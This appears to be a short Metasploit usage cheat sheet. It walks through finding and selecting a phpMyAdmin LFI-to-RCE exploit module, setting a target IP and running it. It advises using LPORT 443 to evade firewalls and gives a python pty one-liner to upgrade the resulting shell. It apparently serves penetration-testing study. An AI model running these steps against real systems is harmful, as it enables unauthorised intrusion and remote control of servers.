# Usage

```search <phpmyadmin>```: Search for modules 

```grep <2018> search <phpmyadmin>```: Filter search for specific disclosure years

```use <exploit/multi/http/phpmyadmin_lfi_rce>```: Choose a module to work with

<img width="741" height="126" alt="image" src="https://github.com/user-attachments/assets/7a853b68-3062-46f8-9061-ae5d6a94ac21" />



```options```: display all options for module, check all required settings

```set <RHOSTS> <10.0.5.28>```: Set a setting to a value (here I am setting Remote Hosts to my target's IP 

```exploit```: Runs the exploit

<img width="1002" height="413" alt="image" src="https://github.com/user-attachments/assets/481942c1-02ef-4748-9501-3faa81a98f41" />


- Setting the LPORT to 443 is important because many firewalls block metasploits default port 4444, sysadmins typically allow ports like 443 or 22.

- Once a shell is created typing ```python3 -c 'import pty;pty.spawn("/bin/bash")'``` creates a usable terminal for you to execute commands in.

